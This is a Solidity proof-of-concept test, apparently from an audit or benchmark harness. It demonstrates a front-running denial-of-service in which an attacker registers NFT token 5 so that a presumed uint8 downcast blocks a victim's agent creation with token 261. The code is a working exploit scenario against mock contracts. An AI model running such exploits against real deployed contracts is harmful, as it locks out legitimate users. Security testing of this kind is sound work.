// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE1);
        address victim = address(0xB0B);
        uint256 lowId = 5;
        uint256 highId = 261; // 5 + 256

        nft.mint(attacker, lowId);
        nft.mint(victim, highId);
        nft.mint(victim, 999);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Probe before: victim creates agent with unrelated tokenId 999 (must succeed)
        bytes memory dataBefore = abi.encodeCall(
            blueprint.createAgentWithNFT,
            (bytes32(uint256(100)), "proposal", address(0), "https://server", uint256(999))
        );
        vm.prank(victim);
        (bool okBefore,) = _probe("nft_agent_dos", address(blueprint), dataBefore);
        assertTrue(okBefore, "before should succeed");

        // Attacker poisons slot lowId
        vm.prank(attacker);
        blueprint.createAgentWithNFT(
            bytes32(uint256(200)), "proposal", address(0), "https://server", lowId
        );

        // Probe after: victim creates agent with highId on fresh projectId
        // If uint8 downcast existed, slot 5 poisoned would block tokenId 261 -> revert.
        bytes memory dataAfter = abi.encodeCall(
            blueprint.createAgentWithNFT,
            (bytes32(uint256(300)), "proposal", address(0), "https://server", highId)
        );
        vm.prank(victim);
        (bool okAfter,) = _probe("nft_agent_dos", address(blueprint), dataAfter);
        assertFalse(okAfter, "after should revert due to collision");
    }
}
